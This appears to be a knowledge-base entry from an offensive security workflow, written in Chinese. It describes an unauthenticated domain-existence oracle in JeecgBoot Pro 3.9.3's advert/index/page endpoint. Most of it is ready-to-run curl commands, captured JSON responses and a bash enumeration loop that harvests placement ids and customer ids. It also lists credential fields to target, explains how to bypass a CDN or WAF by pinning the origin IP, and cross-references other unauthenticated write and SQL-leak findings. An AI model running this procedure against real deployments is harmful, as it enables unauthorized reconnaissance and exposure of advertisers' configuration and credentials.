# JeecgBoot Pro 3.9.3 advert/index/page 匿名读投放域名配置（域名存在性 oracle）

## 前置条件
- JeecgBoot Pro（3.9.x，`jeecg-system-start-3.9.3.jar`）部署了 advert 广告投放模块。
  确认方式：匿名 GET `/jeecgboot/v3/api-docs`，在 paths 里找 `/advert/index/page`（advert 一级前缀在实测实例中有 138 条）。
- 零凭据：不需要 Cookie / Authorization / token / 自定义头。
- 本机若配系统代理，必须 `curl --noproxy '*'`（或 requests `trust_env=False`），否则代理页会造出假 200。

## 步骤 1：未注册域名 → 存在性判据
```bash
curl -sS -k --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' \
  "https://<HOST>/jeecgboot/advert/index/page?ua=Mozilla&platform=pc&host=notexist-<rand>.example.com&url=http%3A%2F%2Fnotexist-<rand>.example.com%2F&referrer=&vm=false"
```
实测响应（HTTP 200，123B，application/json）：
```json
{"code":500,"message":"该域名尚未在本广告平台启用！","result":null,"success":false,"timestamp":1794523360194}
```
→ 这个固定文案就是「域名不在本平台投放」的确定判据。

## 步骤 2：已注册域名 → 匿名读整行配置
```bash
curl -sS -k --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' \
  "https://<HOST>/jeecgboot/advert/index/page?ua=Mozilla&platform=pc&host=ad1.example.com&url=http%3A%2F%2Fad1.example.com%2F&referrer=&vm=false"
```
实测响应（HTTP 200，892B，application/json，字段已按原样列出、仅客户主键脱敏）：
```json
{"code":200,"message":"","result":{
  "id":"1983790996232720386",
  "domain":"<SUBDOMAIN>.example.com",
  "customId":"<REDACTED_CUSTOM_ID>",
  "typeId":"6","ruleId":"6","transform":14,"status":1,"apiCallback":1,
  "jumpStatus":1,
  "jumpTime":"0,1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23",
  "name":null,"blackCity":"","whiteIp":null,"juCode":null,"juPassword":null,
  "wechatAccount":null,"tencentAccount":null,"pangle":null,
  "createBy":"admin","createTime":"2025-10-30 15:00:05",
  "updateBy":"admin","updateTime":"2026-10-16 03:00:55"
 },"success":true,"timestamp":1794523359919}
```

## 步骤 3：把 oracle 做成资产枚举
```bash
# 逐个替换 host/url（url 内保持同一域名），命中即收 id + customId
for d in ad1 ad2 ad3; do
  curl -sS -k --noproxy '*' \
    "https://<HOST>/jeecgboot/advert/index/page?ua=Mozilla&platform=pc&host=$d.example.com&url=http%3A%2F%2F$d.example.com%2F&referrer=&vm=false" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);r=d.get("result") or {};print(d.get("code"),r.get("id"),r.get("customId"),r.get("domain"),d.get("message"))'
	sleep 1
done
```
命中样例（同一广告客户下连出 4 条投放域名）：
```
200  1983790996232720386  <customId>  x3.<domain>
200  1994254741903847425  <customId>  x11.<domain>
200  1994255013443088386  <customId>  x12.<domain>
200  2030890183591837697  <customId>  x16.<domain>
500  None  None  None  该域名尚未在本广告平台启用！
```
用 `customId` 聚合即可确定「同一广告客户名下的全部投放域名」。

## 字段价值 / 敏感度
- 策略面：`typeId` / `ruleId` / `transform` / `status` / `jumpStatus` / `jumpTime`（0-23 小时投放时段）/ `apiCallback`（回调地址开关）/ `blackCity`。
- 凭据面（本例为 null，非空即高价值）：`whiteIp`、`juCode` / `juPassword`（聚划算类投放凭据）、`wechatAccount`、`tencentAccount`、`pangle`（穿山甲）相关账户字段、`userActionSet`。
- 关联面：`createBy` / `updateBy`（后台账号名，本例为 admin）、`createTime` / `updateTime`（投放上线时间线）。

## 失败 / 误判排查
1. 返回 HTML、SPA 首页或 401/403：context-path 可能不是 `/jeecgboot`，试 `/jeecg-boot/advert/index/page`、`/advert/index/page`。
2. 报参数异常：`ua`、`platform`、`host`、`url`、`referrer`、`vm` 六个 query 参数要带齐（可以为空串，但键要在）。
3. 返回的 500 文案不是「该域名尚未在本广告平台启用！」而是别的 SQL/参数异常 → 不算命中，可能模块未初始化。
4. 有 CDN/WAF 时先 `--resolve <HOST>:443:<ORIGIN_IP>` 钉源站；看到挑战页/拦截页一律不算。
5. **定性边界（2026-11-13 修订）**：`/advert/index/**` 是整族放行的白名单——同控制器的 `getDomianById`、`apiCallBack`、`addMessage` 实测同样匿名可达，其中 `addMessage` 可未认证写入留言（见 kb `jeecgboot-pro-advert-index-addmessage-unauth-write`，id=1366）；但 `sys/*`、`advert/custom/*` 仍返回 401。结论应写成「advert/index 族白名单放行」，不要扩大成「整站未授权」，也不要反过来断言「只有 page 一个口子」。

## 同目标关联情报
- 同实例匿名 `/jeecgboot/v3/api-docs` 泄露 757 条路由（advert 138 条）+ `advert/index/apiCallBack` 匿名回显 SQL 异常（库名 advert、jar 绝对路径）→ 见知识库 kb 1359 `jeecgboot-pro-apidocs-unauth-757paths-advert-callback-sql-er`。
- 本条是那份路由地图里 `advert` tag 的可利用落地项之一：先用 api-docs 拿地图，再按 tag 逐条做只读匿名探测，`index/page` 这类面向落地页的接口通常漏鉴权。